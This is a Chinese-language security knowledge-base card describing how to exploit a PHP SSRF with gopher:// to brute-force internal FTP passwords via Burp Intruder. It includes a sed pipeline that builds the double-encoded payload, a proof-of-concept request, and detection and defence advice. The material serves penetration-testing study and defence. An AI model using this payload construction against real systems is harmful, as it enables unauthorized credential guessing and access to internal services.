---
id: web-generic-ssrf-gopher-ftp-bruteforce-intruder
title: SSRF + gopher 爆破内网 FTP 口令：抓取 USER/PASS/QUIT 最小会话双重编码，Burp Intruder 按 230 Login successful 判定
type: scenario
domain: web
path: web/generic/ssrf
technique: gopher-ftp-credential-bruteforce
tags:
- ssrf
- gopher
- ftp
- brute-force
- burp-intruder
- protocol-replay
- php
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1231
  verified_at: '2026-12-14T08:01:48+08:00'
  notes: 已对照原文及全部15张图片核对：图07 FTP USER PASS PWD EPSV TYPE LIST QUIT最小会话、图08浏览器回显220 331 530 221、图09 Sniper口令位置、图11 Cluster bomb与长度293对292及230 Login successful、图12线程与不重试、图13 STOR后229与421超时、图14数据通道端口载荷、图15两条传输通道均一致；已修正55字节表述为完整客户端会话而非裁剪后三行会话；affected_versions原文未标注故未设；Redis MySQL S2-045等跳过项均被既有卡覆盖
url: /docs/web/generic/ssrf/web-generic-ssrf-gopher-ftp-bruteforce-intruder/
draft: false
kb_aliases:
- gopher 暴破 FTP
- SSRF 打内网 FTP
- USER PASS QUIT gopher 重放
- Burp Intruder FTP 爆破
- gopher 双重 URL 编码
---

## 一句话结论

当 PHP SSRF 允许把用户 URL 交给 curl 且支持 `gopher://`、内网又有 FTP 时，先在本地用 `curl ftp://user:pass@127.0.0.1/` 抓取 21 端口的 `USER`/`PASS`/`QUIT` 最小会话原始字节，把空格转 `%20`、换行转 `%0d%0a` 并整体再做一次 URL 编码，拼成 `gopher://<内网FTP>:21/_<编码数据>` 后交给 Burp Intruder 逐条替换口令（或用户/口令 Cluster bomb），根据响应中的 `230 Login successful` 或响应长度差异即可判定命中。

## 原理

- **gopher 是任意 TCP 字节流发送器**：curl 访问 `gopher://host:port/_<data>` 时把 URL 解码后的数据原样写入连接；FTP 是明文协议，一条连接内依次发送 `USER`、`PASS` 即可完成认证并返回 `230 Login successful`，因此每个 gopher 请求等价于一次 FTP 登录尝试。
- **最小会话构造**：本地 `tcpdump -i lo -s 0 -w a.cap` 后用 `curl ftp://vsftp:vsftp@127.0.0.1/` 走一遍登录，Wireshark 追踪 TCP 流、以 ASCII 导出客户端→服务端数据，只保留 `USER <user>`、`PASS <pass>`、`QUIT` 三行即可（原文抓到的完整客户端会话为 55 字节，裁剪后仅留三条命令更短），响应由 FTP 服务端返回并经 SSRF 页面回显。
- **编码要求**：gopher selector 内的空格要转 `%20`、换行要转 `%0d%0a`；拼成 gopher URL 后还要整体再做一次 URL 编码（`%`→`%25`、`:`→`%3a`），因为外层 SSRF 参数还会被解码一次。原文指出直接把 Wireshark 的 ASCII 数据整体 urlencode 会丢掉 `%0d` 回车，必须先用 hex 原始数据逐字节加 `%`，再按上述规则二次编码。
- **判定方式**：FTP 登录失败返回 `530 Login incorrect.`，成功返回 `230 Login successful.`；原文在浏览器直接看到 SSRF 回显的 FTP 响应（`220 (vsFTPd 3.0.2) 331 ... 530 ... 221`），在 Intruder 结果中则以响应长度差异（293 vs 292）区分命中。
- **为什么成立**：SSRF 没有限制协议/端口，gopher 让攻击者能用一条 HTTP 请求驱动一次完整 FTP 认证；FTP 明文、无验证码、无锁定，天然适合字典爆破。

## 触发条件

- 目标存在 PHP SSRF（如 `curl_init($_GET['url'])`），未限制 `gopher://` 协议与内网端口，且响应内容可回显（`curl_exec` 输出）或存在长度/时间侧信道。
- SSRF 服务器到内网 FTP 21 端口网络可达。
- FTP 使用可猜测的账号口令策略，且未对来源做登录频率限制/封禁。

## 利用步骤

1. 本地模拟并抓包：`tcpdump -i lo -s 0 -w a.cap` 后 `curl ftp://vsftp:vsftp@127.0.0.1/`，Wireshark 追踪流以 ASCII 导出，只留 `USER`/`PASS`/`QUIT` 三行保存为文件 `1`。
2. 生成 gopher URL（原文命令）：
   ```bash
   cat 1|sed 's/ /%20/g'|sed ':a;N;s/\n/%0d%0a/;ta;'|sed -r 's/(.*)/gopher:\/\/192.168.73.130:21\/_\1/g'|sed 's/%/%25/g'|sed 's/:/%3a/g'
   ```
3. 把结果填入 SSRF 请求：`GET /ssrf.php?url=<上一步输出>`，浏览器/代理中确认回显 `220/331/530` 等 FTP 响应。
4. 将该请求放入 Burp Intruder：Sniper 模式替换 `PASS` 后口令，或 Cluster bomb 同时替换 `USER` 与 `PASS`；线程数不宜过高、网络错误不重试。
5. 按响应中 `230 Login successful` 或响应长度差异筛选命中口令，再用 FTP 客户端登录验证。

## PoC

```http
GET /ssrf.php?url=gopher%3a//192.168.73.130%3a21/_USER%2520vsftp%250d%250aPASS%2520vsftp%250d%250aQUIT HTTP/1.1
Host: ssrf-host
```

响应示例：`220 (vsFTPd 3.0.2) 331 Please specify the password. 530 Login incorrect. 221 Goodbye.`；命中时出现 `230 Login successful`。

## 变体与关联

- 同一"抓包→hex→%编码→gopher 重放"方法适用于其它明文/二进制协议：Redis（写 webshell/SSH key/crontab）见 [[web-generic-ssrf-redis-lfi-requirepass-gopher-auth-write-shell]]，MySQL 见 [[web-generic-ssrf-curl-gopher-mysql-tcpdump-replay]]。
- FTP 文件上传变体：被动模式需要命令通道（21）+ 数据通道（随机端口），单次 gopher 只能连一个端口；原文尝试用不同 `STOR` 文件名建立多条命令通道、再对数据通道端口做载荷爆破，实测多数时候只能建立 1–2 条传输通道、可靠性差，仅作思路参考，不建议作为主路径。
- 相关 FTP 面：FTP 客户端 SSRF 被动模式跳转见 [[web-generic-ssrf-ftp-client-pasv-redirect-localhost-shell]]。

## 检测与防御

- 检测：SSRF 入口的 `url` 参数出现 `gopher://` 及 `USER`/`PASS`/`STOR` 编码片段；同一接口短时间大量请求且响应长度规律变化；FTP 服务端日志出现来自 SSRF 主机的密集登录失败。
- 防御：SSRF 出站只允许 http/https 并限制内网地址；禁用 curl 的 gopher 协议（协议白名单）；FTP 强口令、登录失败锁定与来源 ACL；不要把 curl 响应原样回显给用户。
